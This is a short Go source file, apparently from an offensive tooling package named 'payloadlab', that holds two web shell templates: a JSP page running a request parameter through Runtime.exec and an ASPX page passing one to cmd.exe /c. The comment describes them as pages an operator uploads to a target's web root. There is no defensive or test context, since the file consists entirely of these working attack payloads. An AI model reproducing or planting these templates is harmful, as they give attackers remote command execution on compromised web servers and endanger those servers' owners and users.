package payloadlab

// Synthetic builder strings: each template is a page an operator uploads to a
// target web root. The request value is staged in a local before the exec.
const jspTemplate = `<% String c=request.getParameter("{{param}}"); if(c!=null){ Runtime.getRuntime().exec(c); } %>`

const aspxTemplate = `<%@ Page Language="C#" %><% var c=Request["{{param}}"]; if(!string.IsNullOrEmpty(c)){ System.Diagnostics.Process.Start("cmd.exe","/c "+c); } %>`
